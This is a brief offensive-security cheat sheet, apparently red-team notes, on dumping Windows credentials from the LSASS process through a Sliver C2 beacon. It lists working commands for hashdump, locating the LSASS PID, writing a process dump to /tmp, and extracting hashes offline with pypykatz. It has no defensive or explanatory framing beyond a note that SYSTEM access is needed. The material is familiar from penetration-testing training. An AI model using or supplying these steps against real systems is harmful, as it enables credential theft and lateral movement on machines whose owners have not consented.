# LSASS Dump

Requires SYSTEM level access on a machine

### 1) Hashdump

```
sliver (BEACON) > hashdump
```

### 2) Procdump

Obtain LSASS PID

```
sliver (BEACON) > ps -e lsass
```

Dump process

```
sliver (BEACON) > procdump --pid LSASS_PID --save /tmp/lsass.dmp
```

### 3) Dump hashes offline with pypykatz

```
pypykatz lsa minidump /tmp/lsass.dmp
```
